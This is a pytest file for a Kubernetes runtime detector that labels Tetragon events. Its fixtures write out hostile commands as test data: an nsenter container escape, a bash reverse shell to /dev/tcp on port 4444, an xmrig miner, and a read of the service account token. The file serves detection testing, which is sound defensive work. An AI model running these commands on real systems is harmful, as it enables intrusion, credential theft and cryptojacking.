"""Runtime sensor (kavach/detectors/runtime.py): Tetragon process and file events -> high-precision alarms."""
from __future__ import annotations

import json

from kavach.detectors.runtime import RuntimeBatch, RuntimeSensorDetector, parse


def exec_event(binary, args="", pod="web-1", ns="shop"):
    return json.dumps({"process_exec": {"process": {"binary": binary, "arguments": args,
                                                    "pod": {"namespace": ns, "name": pod, "container": {"name": "web"}}},
                                        "parent": {"binary": "/bin/sh"}}, "node_name": "n1"})


def file_event(binary, path, pod="web-1"):
    return json.dumps({"process_kprobe": {"process": {"binary": binary, "pod": {"namespace": "shop", "name": pod}},
                                          "function_name": "security_file_permission",
                                          "args": [{"file_arg": {"path": path}}, {"int_arg": 4}]}})


def labels(lines):
    evs = [parse(line) for line in lines]
    return sorted((s.subject.name, s.label) for s in RuntimeSensorDetector().detect(RuntimeBatch([e for e in evs if e])))


def test_escape_reverse_shell_miner_and_secret_reads_are_named():
    got = labels([exec_event("/usr/bin/nsenter", "-t 1 -m -u -i -n sh"),
                  exec_event("/bin/bash", "-c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", pod="api-1"),
                  exec_event("/tmp/xmrig", "-o stratum+tcp://pool.example:3333", pod="batch-1"),
                  file_event("/bin/cat", "/var/run/secrets/kubernetes.io/serviceaccount/token", pod="cart-1")])
    assert got == [("api-1", "ReverseShell"), ("batch-1", "CryptoMiner"), ("cart-1", "SensitiveFileRead"),
                   ("web-1", "EscapeAttempt")]


def test_normal_processes_and_events_without_a_pod_are_quiet():
    assert labels([exec_event("/usr/sbin/nginx", "-g daemon off;"), exec_event("/bin/sh", "-c sleep 5"),
                   json.dumps({"process_exec": {"process": {"binary": "/usr/bin/nmap"}}}), "not json"]) == []
